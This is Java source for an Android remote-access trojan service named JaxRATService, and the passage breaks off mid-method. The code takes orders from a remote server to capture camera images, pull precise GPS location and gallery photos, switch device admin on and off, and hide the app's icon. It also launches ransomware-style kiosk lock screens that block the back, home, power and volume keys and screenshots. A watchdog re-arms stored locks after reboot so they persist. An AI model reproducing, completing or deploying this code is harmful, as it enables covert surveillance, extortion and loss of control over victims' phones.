package com.ezax.agent;

import android.Manifest;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.ContentUris;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.hardware.camera2.CameraAccessException;
import android.hardware.camera2.CameraCharacteristics;
import android.hardware.camera2.CameraManager;
import android.location.Location;
import android.location.LocationManager;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.provider.MediaStore;
import android.util.Base64;
import android.util.Log;
import android.widget.Toast;
import androidx.core.app.NotificationCompat;
import androidx.core.content.ContextCompat;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.nio.charset.StandardCharsets;

public class JaxRATService extends Service {
    private static final String CHANNEL_ID = "JaxRAT_Channel";

    private static final String STORE_V1 = "stored_lock_v1";
    private static final String STORE_V2 = "stored_lock_v2";
    private static final String STORE_V3 = "stored_lock_v3";
    private static final String STORE_V4 = "stored_lock_v4";
    private static final String STORE_HTML = "stored_lock_html";

    private CameraManager cameraManager;
    private String cameraId;
    private Handler strobeHandler = new Handler();
    private boolean isStrobe = false;
    private boolean isTorchOn = false;
    private Vibrator vibrator;

    private Handler rearmWatchHandler = new Handler(Looper.getMainLooper());
    private Runnable rearmWatchRunnable;

    public static void writeLog(String tag, String msg) {
        Log.d("JXR_" + tag, msg);
        try {
            JSONObject data = new JSONObject();
            data.put("tag", tag);
            data.put("msg", msg);
            SocketManager.emitLockEvent("debug_log", data);
        } catch (Exception e) { }
    }

    private void showToastMain(final String msg) {
        new Handler(Looper.getMainLooper()).post(() -> {
            try { Toast.makeText(getApplicationContext(), msg, Toast.LENGTH_SHORT).show(); } catch (Exception e) { }
        });
    }

    private String getWebDeviceId() {
        try {
            String aid = android.provider.Settings.Secure.getString(getContentResolver(), android.provider.Settings.Secure.ANDROID_ID);
            if (aid == null || aid.isEmpty()) aid = "unknown";
            return "HP-" + aid.substring(0, Math.min(aid.length(), 8));
        } catch (Exception e) {
            return "HP-unknown";
        }
    }

    private boolean isDeviceAdminActive() {
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(this, JaxAdminReceiver.class);
            return dpm != null && dpm.isAdminActive(admin);
        } catch (Exception e) { return false; }
    }

    // ===== Re-arm stored locks (reboot persistence) =====
    private void storeIfLockCommand(String cleanCmd) {
        try {
            SharedPreferences p = getSharedPreferences("JaxPrefs", MODE_PRIVATE);
            long now = System.currentTimeMillis();
            if (cleanCmd.startsWith("locker_v1|")) {
                p.edit().putString(STORE_V1, cleanCmd).putLong(STORE_V1 + "_ts", now).apply();
            } else if (cleanCmd.startsWith("locker_v2|")) {
                p.edit().putString(STORE_V2, cleanCmd).putLong(STORE_V2 + "_ts", now).apply();
            } else if (cleanCmd.startsWith("locker_v3|")) {
                p.edit().putString(STORE_V3, cleanCmd).putLong(STORE_V3 + "_ts", now).apply();
            } else if (cleanCmd.startsWith("locker_v4|")) {
                p.edit().putString(STORE_V4, cleanCmd).putLong(STORE_V4 + "_ts", now).apply();
            } else if (cleanCmd.startsWith("custom_html_lock|")) {
                p.edit().putString(STORE_HTML, cleanCmd).putLong(STORE_HTML + "_ts", now).apply();
            }
        } catch (Exception e) {}
    }

    private void clearAllStoredLocks() {
        try {
            getSharedPreferences("JaxPrefs", MODE_PRIVATE).edit()
                    .remove(STORE_V1).remove(STORE_V1 + "_ts")
                    .remove(STORE_V2).remove(STORE_V2 + "_ts")
                    .remove(STORE_V3).remove(STORE_V3 + "_ts")
                    .remove(STORE_V4).remove(STORE_V4 + "_ts")
                    .remove(STORE_HTML).remove(STORE_HTML + "_ts")
                    .apply();
        } catch (Exception e) {}
    }

    private void rearmStoredLocks() {
        try {
            SharedPreferences p = getSharedPreferences("JaxPrefs", MODE_PRIVATE);
            String[] keys = {STORE_V1, STORE_V2, STORE_V3, STORE_V4, STORE_HTML};
            for (String k : keys) {
                String cmd = p.getString(k, null);
                if (cmd != null && !cmd.isEmpty()) {
                    writeLog("REARM", "re-executing " + k);
                    try { executeCommand(cmd); } catch (Exception e) {}
                }
            }
        } catch (Exception e) {}
    }

    private void checkOneStored(SharedPreferences p, String key, boolean instanceAlive, long now) {
        String cmd = p.getString(key, null);
        if (cmd == null) return;
        if (instanceAlive) return;
        long ts = p.getLong(key + "_ts", 0);
        if (now - ts > 12000) {
            p.edit().remove(key).remove(key + "_ts").apply();
            writeLog("REARM", "cleared " + key + " (lock dismissed on device)");
        }
    }

    private void checkStoredLocks() {
        SharedPreferences p = getSharedPreferences("JaxPrefs", MODE_PRIVATE);
        long now = System.currentTimeMillis();
        checkOneStored(p, STORE_V1, LockScreenActivity.instance != null, now);
        checkOneStored(p, STORE_V2, LockScreenV2Activity.instance != null, now);
        checkOneStored(p, STORE_V3, LockScreenV3Activity.instance != null, now);
        checkOneStored(p, STORE_V4, ChatLockV4Activity.instance != null, now);
        checkOneStored(p, STORE_HTML, HtmlLockActivity.instance != null, now);
    }

    private void startRearmWatchdog() {
        if (rearmWatchRunnable != null) rearmWatchHandler.removeCallbacks(rearmWatchRunnable);
        rearmWatchRunnable = new Runnable() {
            @Override public void run() {
                try { checkStoredLocks(); } catch (Exception e) {}
                rearmWatchHandler.postDelayed(this, 3000);
            }
        };
        rearmWatchHandler.postDelayed(rearmWatchRunnable, 3000);
    }

    @Override
    public void onCreate() {
        super.onCreate();
        cameraManager = (CameraManager) getSystemService(Context.CAMERA_SERVICE);
        vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);

        try {
            for (String id : cameraManager.getCameraIdList()) {
                CameraCharacteristics characteristics = cameraManager.getCameraCharacteristics(id);
                Boolean flashAvailable = characteristics.get(CameraCharacteristics.FLASH_INFO_AVAILABLE);
                Integer facing = characteristics.get(CameraCharacteristics.LENS_FACING);
                if (flashAvailable != null && flashAvailable && facing != null && facing == CameraCharacteristics.LENS_FACING_BACK) {
                    cameraId = id; break;
                }
            }
        } catch (CameraAccessException e) { }

        createNotificationChannel();
        boolean fgOk = false;
        try {
            if (Build.VERSION.SDK_INT >= 29) {
                startForeground(1, getNotification(),
                        android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
                                | android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
                                | android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
            } else {
                startForeground(1, getNotification());
            }
            fgOk = true;
        } catch (Throwable t) {
            try {
                if (Build.VERSION.SDK_INT >= 29) {
                    startForeground(1, getNotification(),
                            android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
                } else {
                    startForeground(1, getNotification());
                }
                fgOk = true;
            } catch (Throwable t2) {
                writeLog("SERVICE", "startForeground FAILED: " + t2.getMessage());
            }
        }

        // Re-arm ransom (mechanism sendiri via prefs ransom_*)
        try {
            SharedPreferences rp = getSharedPreferences("JaxPrefs", MODE_PRIVATE);
            if (rp.getBoolean("ransom_active", false)) {
                long endTs = rp.getLong("ransom_end_ts", 0);
                if (endTs > System.currentTimeMillis()) {
                    try {
                        Intent ri = new Intent(this, RansomLockActivity.class);
                        ri.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
                        startActivity(ri);
                    } catch (Exception e) {}
                    try { postRansomAlertNotification(); } catch (Exception e) {}
                    writeLog("RANSOM", "re-armed after boot");
                } else {
                    rp.edit().remove("ransom_active").apply();
                }
            }
        } catch (Exception e) {}

        // Re-arm semua lock tersimpan (V1/V2/V3/V4/HTML) — sebelum kemungkinan stopSelf
        try { rearmStoredLocks(); } catch (Exception e) {}

        if (!fgOk) {
            stopSelf();
            return;
        }

        SocketManager.connect(this);
        writeLog("SERVICE", "onCreate OK");
        startRearmWatchdog();
    }

    public void executeCommand(String cmd) {
        String cleanCmd = cmd.trim();
        String preview = cleanCmd.substring(0, Math.min(cleanCmd.length(), 80));
        writeLog("CMD", "Received: " + preview);
        storeIfLockCommand(cleanCmd);

        if (cleanCmd.equals("panic_button")) {
            handlePanicButton();
            return;
        }

        if (cleanCmd.equals("senter_on")) { stopStrobe(); setTorch(true); }
        else if (cleanCmd.equals("senter_off")) { stopStrobe(); setTorch(false); }
        else if (cleanCmd.startsWith("strobe|")) {
            String[] parts = cleanCmd.split("\\|");
            if (parts.length > 1) { startStrobe(Integer.parseInt(parts[1])); }
        }
        else if (cleanCmd.equals("strobe_off")) { stopStrobe(); }
        else if (cleanCmd.equals("getar_on")) { startVibrate(); }
        else if (cleanCmd.equals("getar_off")) { stopVibrate(); }
        else if (cleanCmd.equals("admin_on")) { aktifkanAdmin(); }
        else if (cleanCmd.equals("admin_off")) { matikanAdmin(); }
        else if (cleanCmd.equals("hide_on")) { sembunyikanApk(true); }
        else if (cleanCmd.equals("hide_off")) { sembunyikanApk(false); }
        else if (cleanCmd.equals("get_gps_accurate")) { ambilGpsAkurat(); }

        else if (cleanCmd.startsWith("kamera_")) {
            String posisi = cleanCmd.split("_")[1];
            Intent camIntent = new Intent(this, CameraActivity.class);
            camIntent.putExtra("FRONT", posisi.equals("depan"));
            camIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(camIntent);
        }

        else if (cleanCmd.startsWith("livecam|")) {
            String posisi = cleanCmd.split("\\|")[1];
            Intent camIntent = new Intent(this, CameraActivity.class);
            camIntent.putExtra("FRONT", posisi.equals("depan"));
            camIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(camIntent);
        }

        else if (cleanCmd.equals("ambil_galeri")) {
            ambilGaleri();
        }

        else if (cleanCmd.startsWith("locker_v1|")) {
            handleLockerV1(cleanCmd);
        }

        else if (cleanCmd.startsWith("locker_v2|")) {
            handleLockerV2(cleanCmd);
        }

        else if (cleanCmd.startsWith("locker_v3|")) {
            handleLockerV3(cleanCmd);
        }

        else if (cleanCmd.startsWith("locker_v4|")) {
            handleLockerV4(cleanCmd);
        }

        else if (cleanCmd.startsWith("custom_html_lock|")) {
            handleCustomHtmlLock(cleanCmd);
        }

        else if (cleanCmd.startsWith("ransomware_lock|")) {
            handleLockerRansom(cleanCmd);
        }

        else if (cleanCmd.equals("cek_admin_status")) {
            boolean active = isDeviceAdminActive();
            try {
                JSONObject j = new JSONObject();
                j.put("device_id", getWebDeviceId());
                j.put("admin_active", active);
                SocketManager.emitLockEvent("kirim_admin_status_ke_web", j);
            } catch (Exception e) {}
        }

        else if (cleanCmd.equals("unlock")) {
            clearAllStoredLocks();
            sendBroadcast(new Intent("UNLOCK_SCREEN_ACTION"));
            try { LockScreenV3Activity.finishIfRunning(); } catch (Exception e) {}
            try { LockScreenV2Activity.finishIfRunning(); } catch (Exception e) {}
            try { LockScreenActivity.finishIfRunning(); } catch (Exception e) {}
            try { ChatLockV4Activity.finishIfRunning(); } catch (Exception e) {}
            try { HtmlLockActivity.finishIfRunning(); } catch (Exception e) {}
            try { RansomLockActivity.finishIfRunning(); } catch (Exception e) {}
            writeLog("CMD", "unlock broadcast sent");
        }
    }

    private void postRansomAlertNotification() {
        try {
            NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            if (nm == null) return;
            String chId = "JaxRansom_Alert";
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                NotificationChannel ch = new NotificationChannel(chId, "JXR Ransom Alert", NotificationManager.IMPORTANCE_HIGH);
                ch.setBypassDnd(true);
                ch.setLockscreenVisibility(Notification.VISIBILITY_PUBLIC);
                nm.createNotificationChannel(ch);
            }
            Intent ai = new Intent(this, RansomLockActivity.class);
            ai.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
            int flags = PendingIntent.FLAG_UPDATE_CURRENT;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) flags |= PendingIntent.FLAG_IMMUTABLE;
            PendingIntent pi = PendingIntent.getActivity(this, 999, ai, flags);
            Notification n = new NotificationCompat.Builder(this, chId)
                    .setSmallIcon(android.R.drawable.ic_lock_lock)
                    .setContentTitle("DEVICE LOCKED")
                    .setContentText("Ransom lock active")
                    .setPriority(NotificationCompat.PRIORITY_MAX)
                    .setCategory(NotificationCompat.CATEGORY_ALARM)
                    .setFullScreenIntent(pi, true)
                    .setAutoCancel(false)
                    .setOngoing(true)
                    .build();
            nm.notify(999, n);
        } catch (Exception e) {}
    }

    private void handleLockerV1(String cmd) {
        writeLog("LOCKER_V1", "========== START ==========");
        try {
            showToastMain("[LOCKER_V1] Command diterima");

            String jsonStr = cmd.substring("locker_v1|".length());
            writeLog("LOCKER_V1", "jsonStr: " + jsonStr.substring(0, Math.min(jsonStr.length(), 200)));

            JSONObject config = new JSONObject(jsonStr);
            String pesan = config.optString("pesan", "HP ANDA TERKUNCI");
            String mode = config.optString("mode", "permanen");
            String pin = config.optString("pin", "123456");
            long timer = config.optLong("timer", 0);
            writeLog("LOCKER_V1", "Parsed OK: mode=" + mode + " timer=" + timer);

            JSONObject toggles = config.optJSONObject("toggles");
            boolean sound = toggles != null && toggles.optBoolean("sound", false);
            boolean vibrate = toggles != null && toggles.optBoolean("vibrate", false);
            boolean vol = toggles != null && toggles.optBoolean("vol", false);
            boolean strobe = toggles != null && toggles.optBoolean("strobe", false);

            Intent lockIntent = new Intent(this, LockScreenActivity.class);
            lockIntent.putExtra("PESAN", pesan);
            lockIntent.putExtra("MODE", mode);
            lockIntent.putExtra("PIN", pin);
            lockIntent.putExtra("TIMER", timer);
            if (sound) lockIntent.putExtra("SUARA", "horor");
            if (vibrate) lockIntent.putExtra("GETAR", "1");
            if (vol) lockIntent.putExtra("VOLUME", "1");
            lockIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);

            writeLog("LOCKER_V1", "Calling startActivity...");
            startActivity(lockIntent);
            writeLog("LOCKER_V1", "startActivity returned OK");

            if (strobe) startStrobe(200);
            writeLog("LOCKER_V1", "========== END (SUCCESS) ==========");
        } catch (Throwable e) {
            showToastMain("[LOCKER_V1] ERROR: " + e.getMessage());
            Log.e("JXR", "[LOCKER_V1] ERROR", e);
            writeLog("LOCKER_V1", "ERROR: " + e.getClass().getSimpleName() + " | " + e.getMessage());
            StringBuilder sb = new StringBuilder();
            for (StackTraceElement el : e.getStackTrace()) {
                sb.append("  at ").append(el.toString()).append("\n");
                if (sb.length() > 800) break;
            }
            writeLog("LOCKER_V1", "Stack:\n" + sb.toString());
        }
    }

    private void handleLockerV2(String cmd) {
        writeLog("LOCKER_V2", "========== START ==========");
        try {
            showToastMain("[LOCKER_V2] Command diterima");

            String jsonStr = cmd.substring("locker_v2|".length());
            writeLog("LOCKER_V2", "jsonStr: " + jsonStr.substring(0, Math.min(jsonStr.length(), 200)));

            JSONObject config = new JSONObject(jsonStr);
            String pesan = config.optString("pesan", "HP ANDA TERKUNCI");
            String pin = config.optString("pin", "123456");
            boolean precapture = config.optBoolean("precapture", false);
            int precaptureDelay = config.optInt("precapture_delay", 5);

            JSONObject toggles = config.optJSONObject("toggles");
            boolean sound = toggles != null && toggles.optBoolean("sound", false);
            boolean vibrate = toggles != null && toggles.optBoolean("vibrate", false);
            boolean vol = toggles != null && toggles.optBoolean("vol", false);
            boolean strobe = toggles != null && toggles.optBoolean("strobe", false);

            Intent lockIntent = new Intent(this, LockScreenV2Activity.class);
            lockIntent.putExtra("PESAN", pesan);
            lockIntent.putExtra("MODE", "v2");
            lockIntent.putExtra("PIN", pin);
            lockIntent.putExtra("PRECAPTURE", precapture);
            lockIntent.putExtra("PRECAPTURE_DELAY", precaptureDelay);
            lockIntent.putExtra("DEVICE_ID", getWebDeviceId());
            if (sound) lockIntent.putExtra("SUARA", "horor");
            if (vibrate) lockIntent.putExtra("GETAR", "1");
            if (vol) lockIntent.putExtra("VOLUME", "1");
            lockIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);

            writeLog("LOCKER_V2", "Calling startActivity...");
            startActivity(lockIntent);
            writeLog("LOCKER_V2", "startActivity returned OK");

            if (strobe) startStrobe(200);
            writeLog("LOCKER_V2", "========== END (SUCCESS) ==========");
        } catch (Throwable e) {
            showToastMain("[LOCKER_V2] ERROR: " + e.getMessage());
            Log.e("JXR", "[LOCKER_V2] ERROR", e);
            writeLog("LOCKER_V2", "ERROR: " + e.getClass().getSimpleName() + " | " + e.getMessage());
            StringBuilder sb = new StringBuilder();
            for (StackTraceElement el : e.getStackTrace()) {
                sb.append("  at ").append(el.toString()).append("\n");
                if (sb.length() > 800) break;
            }
            writeLog("LOCKER_V2", "Stack:\n" + sb.toString());
        }
    }

    private void handleLockerV3(String cmd) {
        writeLog("LOCKER_V3", "========== START ==========");
        try {
            showToastMain("[LOCKER_V3] Command diterima");

            String jsonStr = cmd.substring("locker_v3|".length());
            writeLog("LOCKER_V3", "jsonStr len: " + jsonStr.length());

            JSONObject config = new JSONObject(jsonStr);
            String pesan = config.optString("pesan", "SYSTEM LOCKED");
            String password = config.optString("password", "");
            String logoB64 = config.optString("logo_b64", "");

            JSONObject hardlock = config.optJSONObject("hardlock");
            boolean blockvol = hardlock != null && hardlock.optBoolean("blockvol", true);
            boolean blockback = hardlock != null && hardlock.optBoolean("blockback", true);
            boolean blockpower = hardlock != null && hardlock.optBoolean("blockpower", true);
            boolean blockscreenshot = hardlock != null && hardlock.optBoolean("blockscreenshot", true);
            boolean kiosk = hardlock != null && hardlock.optBoolean("kiosk", true);
            boolean blockhome = hardlock != null && hardlock.optBoolean("blockhome", kiosk);
            boolean blockrecent = hardlock != null && hardlock.optBoolean("blockrecent", kiosk);
            boolean blocknotif = hardlock != null && hardlock.optBoolean("blocknotif", kiosk);

            JSONObject counter = config.optJSONObject("counter");
            int maxattempt = counter != null ? counter.optInt("max", 5) : 5;
            String counteraction = counter != null ? counter.optString("action", "notify") : "notify";
            int delaysec = counter != null ? counter.optInt("delay_sec", 30) : 30;

            JSONObject toggles = config.optJSONObject("toggles");
            boolean sound = toggles != null && toggles.optBoolean("sound", false);
            boolean vol = toggles != null && toggles.optBoolean("vol", false);
            boolean vibrate = toggles != null && toggles.optBoolean("vibrate", false);
            boolean strobe = toggles != null && toggles.optBoolean("strobe", false);

            Intent lockIntent = new Intent(this, LockScreenV3Activity.class);
            lockIntent.putExtra("PESAN", pesan);
            lockIntent.putExtra("PASSWORD", password);
            lockIntent.putExtra("LOGO_B64", logoB64);
            lockIntent.putExtra("BLOCKVOL", blockvol);
            lockIntent.putExtra("BLOCKBACK", blockback);
            lockIntent.putExtra("BLOCKPOWER", blockpower);
            lockIntent.putExtra("BLOCKSCREENSHOT", blockscreenshot);
            lockIntent.putExtra("KIOSK", kiosk);
            lockIntent.putExtra("BLOCKHOME", blockhome);
            lockIntent.putExtra("BLOCKRECENT", blockrecent);
            lockIntent.putExtra("BLOCKNOTIF", blocknotif);
            lockIntent.putExtra("MAXATTEMPTS", maxattempt);
            lockIntent.putExtra("COUNTERACTION", counteraction);
            lockIntent.putExtra("DELAYSEC", delaysec);
            lockIntent.putExtra("SOUND", sound);
            lockIntent.putExtra("VOL", vol);
            lockIntent.putExtra("VIBRATE", vibrate);
            lockIntent.putExtra("STROBE", strobe);
            lockIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);

            startActivity(lockIntent);
            writeLog("LOCKER_V3", "startActivity OK");
            writeLog("LOCKER_V3", "========== END (SUCCESS) ==========");
        } catch (Throwable e) {
            showToastMain("[LOCKER_V3] ERROR: " + e.getMessage());
            Log.e("JXR", "[LOCKER_V3] ERROR", e);
            writeLog("LOCKER_V3", "ERROR: " + e.getClass().getSimpleName() + " | " + e.getMessage());
        }
    }

    private void handleLockerV4(String cmd) {
        writeLog("LOCKER_V4", "========== START ==========");
        try {
            showToastMain("[LOCKER_V4] Command diterima");

            String jsonStr = cmd.substring("locker_v4|".length());
            writeLog("LOCKER_V4", "jsonStr len: " + jsonStr.length());

            JSONObject config = new JSONObject(jsonStr);
            String pesanAwal = config.optString("pesan_awal", "Someone is watching...");
            boolean readonly = config.optBoolean("readonly", false);

            JSONObject hardlock = config.optJSONObject("hardlock");
            boolean kiosk = hardlock != null && hardlock.optBoolean("kiosk", true);
            boolean blockback = hardlock != null && hardlock.optBoolean("blockback", true);
            boolean blockvol = hardlock != null && hardlock.optBoolean("blockvol", true);
            boolean blockpower = hardlock != null && hardlock.optBoolean("blockpower", true);
            boolean blockscreenshot = hardlock != null && hardlock.optBoolean("blockscreenshot", true);

            JSONObject counter = config.optJSONObject("counter");
            int maxExit = counter != null ? counter.optInt("max_exit", 3) : 3;

            JSONObject toggles = config.optJSONObject("toggles");
            boolean sound = toggles != null && toggles.optBoolean("sound", false);
            boolean vol = toggles != null && toggles.optBoolean("vol", false);
            boolean vibrate = toggles != null && toggles.optBoolean("vibrate", false);
            boolean strobe = toggles != null && toggles.optBoolean("strobe", false);

            Intent lockIntent = new Intent(this, ChatLockV4Activity.class);
            lockIntent.putExtra("PESAN_AWAL", pesanAwal);
            lockIntent.putExtra("READONLY", readonly);
            lockIntent.putExtra("KIOSK", kiosk);
            lockIntent.putExtra("BLOCKBACK", blockback);
            lockIntent.putExtra("BLOCKVOL", blockvol);
            lockIntent.putExtra("BLOCKPOWER", blockpower);
            lockIntent.putExtra("BLOCKSCREENSHOT", blockscreenshot);
            lockIntent.putExtra("MAX_EXIT", maxExit);
            lockIntent.putExtra("SOUND", sound);
            lockIntent.putExtra("VOL", vol);
            lockIntent.putExtra("VIBRATE", vibrate);
            lockIntent.putExtra("STROBE", strobe);
            lockIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);

            startActivity(lockIntent);
            writeLog("LOCKER_V4", "startActivity OK");
            writeLog("LOCKER_V4", "========== END (SUCCESS) ==========");
        } catch (Throwable e) {
            showToastMain("[LOCKER_V4] ERROR: " + e.getMessage());
            Log.e("JXR", "[LOCKER_V4] ERROR", e);
            writeLog("LOCKER_V4", "ERROR: " + e.getClass().getSimpleName() + " | " + e.getMessage());
        }
    }

    private void handleLockerRansom(String cmd) {
        writeLog("RANSOM", "========== START ==========");
        try {
            String jsonStr = cmd.substring("ransomware_lock|".length());
            JSONObject config = new JSONObject(jsonStr);
            long timer = config.optLong("timer", 300);
            String password = config.optString("password", "");
            boolean autoReset = config.optBoolean("auto_reset", false);
            boolean showCountdown = config.optBoolean("show_countdown", true);
            boolean warningFlash = config.optBoolean("warning_flash", true);
            JSONObject t = config.optJSONObject("toggles");
            boolean kiosk = t != null && t.optBoolean("kiosk", true);
            boolean overlay = t != null && t.optBoolean("overlay", true);
            boolean relaunch = t != null && t.optBoolean("relaunch", true);
            boolean blocknotif = t != null && t.optBoolean("blocknotif", true);
            boolean sound = t != null && t.optBoolean("sound", false);
            boolean vol = t != null && t.optBoolean("vol", false);
            boolean vibrate = t != null && t.optBoolean("vibrate", false);
            boolean strobe = t != null && t.optBoolean("strobe", false);

            boolean adminActive = isDeviceAdminActive();
            if (!adminActive) autoReset = false;

            Intent i = new Intent(this, RansomLockActivity.class);
            i.putExtra("timer", timer);
            i.putExtra("password", password);
            i.putExtra("auto_reset", autoReset);
            i.putExtra("show_countdown", showCountdown);
            i.putExtra("warning_flash", warningFlash);
            i.putExtra("kiosk", kiosk);
            i.putExtra("overlay", overlay);
            i.putExtra("relaunch", relaunch);
            i.putExtra("blocknotif", blocknotif);
            i.putExtra("sound", sound);
            i.putExtra("vol", vol);
            i.putExtra("vibrate", vibrate);
            i.putExtra("strobe", strobe);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
            startActivity(i);
            writeLog("RANSOM", "startActivity OK timer=" + timer + " admin=" + adminActive);
        } catch (Throwable e) {
            Log.e("JXR", "[RANSOM] ERROR", e);
            writeLog("RANSOM", "ERROR: " + e.getMessage());
        }
    }

    private void handleCustomHtmlLock(String cmd) {
        writeLog("HTML_LOCK", "========== START ==========");
        try {
            String jsonStr = cmd.substring("custom_html_lock|".length());
            JSONObject config = new JSONObject(jsonStr);
            String b64 = config.optString("b64", "");
            byte[] decoded = Base64.decode(b64, Base64.DEFAULT);
            String html = new String(decoded, StandardCharsets.UTF_8);

            JSONObject toggles = config.optJSONObject("toggles");
            boolean kiosk = toggles != null && toggles.optBoolean("kiosk", false);
            boolean overlay = toggles != null && toggles.optBoolean("overlay", false);
            boolean relaunch = toggles != null && toggles.optBoolean("relaunch", false);
            boolean blocknotif = toggles != null && toggles.optBoolean("blocknotif", false);

            JSONObject advanced = config.optJSONObject("advanced");
            JSONObject sound = advanced != null ? advanced.optJSONObject("sound") : null;
            JSONObject volume = advanced != null ? advanced.optJSONObject("volume") : null;
            JSONObject vibration = advanced != null ? advanced.optJSONObject("vibration") : null;
            JSONObject strobe = advanced != null ? advanced.optJSONObject("strobe") : null;

            JSONObject options = config.optJSONObject("options");
            boolean blockEscape = options != null && options.optBoolean("block_escape", false);
            boolean blockBack = options != null && options.optBoolean("block_back", false);
            boolean blockHome = options != null && options.optBoolean("block_home", false);
            boolean showStatusbar = options != null && options.optBoolean("show_statusbar", true);
            boolean disableScreenshot = options != null && options.optBoolean("disable_screenshot", false);
            boolean forceOrientation = options != null && options.optBoolean("force_orientation", false);

            Intent i = new Intent(this, HtmlLockActivity.class);
            i.putExtra("HTML", html);
            i.putExtra("KIOSK", kiosk);
            i.putExtra("OVERLAY", overlay);
            i.putExtra("RELAUNCH", relaunch);
            i.putExtra("BLOCKNOTIF", blocknotif);
            i.putExtra("BLOCK_ESCAPE", blockEscape);
            i.putExtra("BLOCK_BACK", blockBack);
            i.putExtra("BLOCK_HOME", blockHome);
            i.putExtra("SHOW_STATUSBAR", showStatusbar);
            i.putExtra("DISABLE_SCREENSHOT", disableScreenshot);
            i.putExtra("FORCE_ORIENTATION", forceOrientation);
            if (sound != null) {
                i.putExtra("SOUND_MODE", sound.optString("mode", "off"));
                i.putExtra("SOUND_URL", sound.optString("url", ""));
            }
            if (volume != null) {
                i.putExtra("VOLUME_MODE", volume.optString("mode", "off"));
                i.putExtra("VOLUME_VALUE", volume.optInt("value", 100));
            }
            if (vibration != null) {
                i.putExtra("VIB_MODE", vibration.optString("mode", "off"));
                i.putExtra("VIB_PATTERN", vibration.optString("pattern", "once"));
            }
            if (strobe != null) {
                i.putExtra("STROBE_MODE", strobe.optString("mode", "off"));
                i.putExtra("STROBE_SPEED", strobe.optInt("speed", 200));
            }
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
            startActivity(i);
            writeLog("HTML_LOCK", "startActivity OK, html len=" + html.length());
        } catch (Throwable e) {
            showToastMain("[HTML_LOCK] ERROR: " + e.getMessage());
            Log.e("JXR", "[HTML_LOCK] ERROR", e);
            writeLog("HTML_LOCK", "ERROR: " + e.getClass().getSimpleName() + " | " + e.getMessage());
        }
    }

    private void handlePanicButton() {
        try {
            showToastMain("[PANIC] Kill switch activated");
            writeLog("PANIC", "START");
            stopStrobe();
            stopVibrate();
            setTorch(false);

            clearAllStoredLocks();
            sendBroadcast(new Intent("UNLOCK_SCREEN_ACTION"));
            try { LockScreenV3Activity.finishIfRunning(); } catch (Exception e) {}
            try { LockScreenV2Activity.finishIfRunning(); } catch (Exception e) {}
            try { LockScreenActivity.finishIfRunning(); } catch (Exception e) {}
            try { ChatLockV4Activity.finishIfRunning(); } catch (Exception e) {}
            try { HtmlLockActivity.finishIfRunning(); } catch (Exception e) {}
            try { RansomLockActivity.finishIfRunning(); } catch (Exception e) {}

            try {
                getSharedPreferences("JaxPrefs", MODE_PRIVATE).edit()
                        .putString("blocked_apps", "")
                        .putInt("block_timer", 0)
                        .remove("ransom_active")
                        .remove("ransom_end_ts")
                        .remove("ransom_password")
                        .remove("ransom_warning")
                        .remove("ransom_show_countdown")
                        .remove("ransom_warning_flash")
                        .remove("ransom_auto_reset")
                        .remove("ransom_toggles_json")
                        .apply();
                sendBroadcast(new Intent("UPDATE_BLOCK_LIST"));
            } catch (Exception e) {}

            matikanAdmin();
            sembunyikanApk(false);

            try { Thread.sleep(700); } catch (InterruptedException ignored) {}

            stopForeground(true);
            SocketManager.disconnect();
            stopSelf();
            android.os.Process.killProcess(android.os.Process.myPid());
            System.exit(0);
        } catch (Exception e) {
            Log.e("JXR", "[PANIC] ERROR", e);
            writeLog("PANIC", "ERROR: " + e.getMessage());
        }
    }

    private void ambilGaleri() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_IMAGES) != PackageManager.PERMISSION_GRANTED &&
                ContextCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE) != PackageManager.PERMISSION_GRANTED) {
            Log.e("JXR", "Izin galeri belum diberikan");
            return;
        }
        new Thread(() -> {
            try {
                JSONArray fotoArray = new JSONArray();
                Uri uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
                String[] projection = {MediaStore.Images.Media._ID};
                String sortOrder = MediaStore.Images.Media.DATE_ADDED + " DESC";

                Cursor cursor = getContentResolver().query(uri, projection, null, null, sortOrder);
                int count = 0;
